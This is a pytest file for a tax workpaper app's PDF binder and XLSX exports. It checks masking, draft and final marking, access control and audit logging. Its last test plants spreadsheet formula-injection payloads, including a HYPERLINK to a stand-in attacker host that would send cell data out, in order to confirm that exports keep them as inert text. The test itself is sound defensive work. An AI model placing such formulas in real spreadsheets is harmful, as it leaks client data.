"""Binder PDF + workpaper XLSX exports."""

import io
from urllib.parse import unquote

from app.models.enums import (
    DocType,
    DocumentStatus,
    EngagementStatus,
    ExpectedDocumentSource,
    FlagSeverity,
)
from app.repos.audit_log import list_audit_log
from app.repos.expected_documents import create_expected_document
from app.services.storage import InMemoryStorage
from httpx import AsyncClient
from openpyxl import load_workbook
from pypdf import PdfReader
from sqlalchemy.ext.asyncio import AsyncSession

from tests.conftest import AuthedUser
from tests.review_support import (
    W2_FIELDS,
    Engagement_,
    add_document,
    add_flag,
    make_engagement,
    verify_all_fields,
)

XLSX = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"


async def _scenario(
    session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser, *, final: bool,
    status: EngagementStatus = EngagementStatus.REVIEW,
) -> Engagement_:
    eng = await make_engagement(
        session, admin.firm_id, display_name="O'Brien, Jane & Co.", status=status
    )
    w2, w2_fields = await add_document(session, storage, eng, pages=2, fields=W2_FIELDS)
    interest, _ = await add_document(
        session, storage, eng, doc_type=DocType.FORM_1099_INT, payer_name="Big Bank"
    )
    await add_document(
        session, storage, eng, doc_type=DocType.FORM_1099_DIV, status=DocumentStatus.REJECTED
    )
    await create_expected_document(
        session, admin.firm_id, engagement_id=eng.engagement.id, doc_type=DocType.FORM_1098,
        payer_name="Home Mortgage Co", source=ExpectedDocumentSource.PRIOR_YEAR,
    )
    if final:
        await verify_all_fields(session, w2_fields, admin.user_id)
        w2.status = DocumentStatus.VERIFIED
        interest.status = DocumentStatus.VERIFIED
        w2_fields[2].corrected_value = "50,100.00"
        await add_flag(session, eng, severity=FlagSeverity.ERROR, resolved_by=admin.user_id)
        await add_flag(session, eng, severity=FlagSeverity.WARN, rule_key="open.warning")
    else:
        await add_flag(session, eng, severity=FlagSeverity.ERROR, related=w2_fields[:1])
    await session.flush()
    return eng


def _pdf_text(reader: PdfReader) -> list[str]:
    return [page.extract_text() or "" for page in reader.pages]


async def test_binder_draft(
    client: AsyncClient, db_session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser
) -> None:
    eng = await _scenario(db_session, storage, admin, final=False)
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/binder.pdf", headers=admin.headers
    )
    assert resp.status_code == 200, resp.text
    assert resp.headers["content-type"] == "application/pdf"
    disposition = unquote(resp.headers["content-disposition"])
    assert disposition == 'attachment; filename="O_Brien_Jane_Co_2025_binder_DRAFT.pdf"'

    reader = PdfReader(io.BytesIO(resp.content))
    # cover + TOC + flags + W2 (2 images + field summary) + 1099-INT (1 image + summary)
    assert len(reader.pages) == 8
    texts = _pdf_text(reader)
    assert all("DRAFT" in text for text in texts)
    assert "O'Brien, Jane & Co." in texts[0]
    assert "1098 - Home Mortgage Co" in texts[0]  # missing expected document on the cover
    assert "Table of contents" in texts[1]
    assert "Box 4 is not 6.2% of Box 3" in texts[2]
    assert "***-**-6789" in texts[5] and "123-45-6789" not in texts[5]
    # Rejected documents get no section, only a line on the cover.
    assert "1099-DIV - Acme Corp" in texts[0]
    assert "1099-DIV" not in "".join(texts[1:])

    outline = reader.outline
    titles = [item.title for item in outline if not isinstance(item, list)]
    assert titles == ["Table of contents", "Flags summary", "W2", "1099-INT"]
    children = [item for item in outline if isinstance(item, list)]
    assert [c.title for c in children[0]] == ["W2 - Acme Corp"]
    assert reader.get_destination_page_number(outline[2]) == 3  # W2 starts on page 4
    assert reader.get_destination_page_number(outline[4]) == 6

    entries = [e for e in await list_audit_log(db_session, admin.firm_id) if e.action == "export"]
    assert len(entries) == 1
    assert entries[0].entity_id == eng.engagement.id
    assert entries[0].after == {"format": "binder.pdf", "final": False}


async def test_binder_final_has_no_draft_marking(
    client: AsyncClient, db_session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser
) -> None:
    eng = await _scenario(db_session, storage, admin, final=True, status=EngagementStatus.COMPLETE)
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/binder.pdf", headers=admin.headers
    )
    assert resp.status_code == 200, resp.text  # exports are allowed on complete engagements
    assert resp.headers["content-disposition"].endswith('_binder_FINAL.pdf"')
    reader = PdfReader(io.BytesIO(resp.content))
    texts = _pdf_text(reader)
    assert len(reader.pages) == 8
    assert not any("DRAFT" in text for text in texts)
    assert "FINAL" in texts[0]


async def test_binder_survives_missing_page_image(
    client: AsyncClient, db_session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser
) -> None:
    eng = await make_engagement(db_session, admin.firm_id)
    await add_document(db_session, None, eng, fields=W2_FIELDS)  # no image stored
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/binder.pdf", headers=admin.headers
    )
    assert resp.status_code == 200
    reader = PdfReader(io.BytesIO(resp.content))
    assert "Page image unavailable" in (reader.pages[3].extract_text() or "")


async def test_binder_empty_engagement(
    client: AsyncClient, db_session: AsyncSession, admin: AuthedUser
) -> None:
    eng = await make_engagement(db_session, admin.firm_id, status=EngagementStatus.INTAKE)
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/binder.pdf", headers=admin.headers
    )
    assert resp.status_code == 200
    reader = PdfReader(io.BytesIO(resp.content))
    assert len(reader.pages) == 3  # cover, TOC, flags


async def test_workpaper_draft(
    client: AsyncClient, db_session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser
) -> None:
    eng = await _scenario(db_session, storage, admin, final=False)
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/workpaper.xlsx", headers=admin.headers
    )
    assert resp.status_code == 200, resp.text
    assert resp.headers["content-type"] == XLSX
    assert resp.headers["content-disposition"].endswith('_2025_workpaper_DRAFT.xlsx"')
    wb = load_workbook(io.BytesIO(resp.content))
    assert wb.sheetnames == ["Summary", "W2", "1099-INT", "Flags", "Verification"]

    summary = {row[0]: row[1] for row in wb["Summary"].iter_rows(min_row=2, values_only=True)}
    assert summary["Export status"] == "DRAFT"
    assert summary["Documents"] == 2
    assert summary["Documents rejected"] == 1
    assert summary["Open error flags"] == 1
    assert summary["Expected documents missing"] == 1

    sheet = wb["W2"]
    assert sheet.freeze_panes == "A2"
    header = [c.value for c in sheet[1]]
    assert header[:4] == ["Document ID", "Payer", "Tax year", "Status"]
    assert "Wages, tips, other compensation (Box 1)" in header
    row = {header[i]: c for i, c in enumerate(sheet[2])}
    wages = row["Wages, tips, other compensation (Box 1)"]
    assert wages.value == 50000 and isinstance(wages.value, int | float)  # a real number
    assert "#,##0.00" in wages.number_format
    assert row["Employee's social security number (Box a)"].value == "***-**-6789"
    assert row["Employer identification number (EIN) (Box b)"].value == "12-3456789"
    assert row["Medicare wages and tips (Box 5)"].value is None
    assert sheet.column_dimensions["A"].width == 38

    flags = list(wb["Flags"].iter_rows(min_row=2, values_only=True))
    assert flags[0][:4] == ("error", "w2.ss_tax_rate", "Box 4 is not 6.2% of Box 3", "open")

    verification = list(wb["Verification"].iter_rows(min_row=2, values_only=True))
    assert len(verification) == len(W2_FIELDS)
    assert all(r[4] == "unverified" for r in verification)  # nobody verified anything yet


async def test_workpaper_final_lists_verifier_email(
    client: AsyncClient, db_session: AsyncSession, storage: InMemoryStorage, admin: AuthedUser
) -> None:
    eng = await _scenario(db_session, storage, admin, final=True)
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/workpaper.xlsx", headers=admin.headers
    )
    assert resp.status_code == 200, resp.text
    assert resp.headers["content-disposition"].endswith('_workpaper_FINAL.xlsx"')
    wb = load_workbook(io.BytesIO(resp.content))
    summary = {row[0]: row[1] for row in wb["Summary"].iter_rows(min_row=2, values_only=True)}
    assert summary["Export status"] == "FINAL"
    rows = list(wb["Verification"].iter_rows(min_row=2, values_only=True))
    assert all(r[4] and r[4].endswith("@example.com") for r in rows)
    assert all(r[5] is not None for r in rows)
    assert [r[6] for r in rows].count("yes") == 1
    header = [c.value for c in wb["W2"][1]]
    wages = wb["W2"].cell(row=2, column=header.index("Wages, tips, other compensation (Box 1)") + 1)
    assert wages.value == 50100.0  # the correction wins
    entries = [e for e in await list_audit_log(db_session, admin.firm_id) if e.action == "export"]
    assert entries[0].after == {"format": "workpaper.xlsx", "final": True}


async def test_export_routes_cross_firm_404(
    client: AsyncClient,
    db_session: AsyncSession,
    storage: InMemoryStorage,
    admin: AuthedUser,
    other_firm_admin: AuthedUser,
) -> None:
    eng = await _scenario(db_session, storage, admin, final=False)
    for path in ("binder.pdf", "workpaper.xlsx"):
        resp = await client.get(
            f"/api/engagements/{eng.engagement.id}/export/{path}", headers=other_firm_admin.headers
        )
        assert resp.status_code == 404
    assert not [e for e in await list_audit_log(db_session, admin.firm_id) if e.action == "export"]


async def test_export_requires_auth(client: AsyncClient, db_session: AsyncSession, admin: AuthedUser) -> None:
    eng = await make_engagement(db_session, admin.firm_id)
    resp = await client.get(f"/api/engagements/{eng.engagement.id}/export/binder.pdf")
    assert resp.status_code == 401


async def test_workpaper_never_writes_formulas(
    client: AsyncClient, db_session: AsyncSession, admin: AuthedUser
) -> None:
    """Client names, payer names and values come from documents (and the model):
    a leading "=" must stay text, not become a live formula (security review H1)."""
    evil = '=HYPERLINK("http://attacker.example/?d="&B3,"Open")'
    eng = await make_engagement(db_session, admin.firm_id, display_name=evil)
    await add_document(db_session, None, eng, payer_name="=WEBSERVICE(\"http://x\")")
    resp = await client.get(
        f"/api/engagements/{eng.engagement.id}/export/workpaper.xlsx", headers=admin.headers
    )
    assert resp.status_code == 200, resp.text
    wb = load_workbook(io.BytesIO(resp.content))
    cells = [c for ws in wb.worksheets for row in ws.iter_rows() for c in row]
    assert not [c.coordinate for c in cells if c.data_type == "f"]
    assert any(c.value == evil for c in cells)
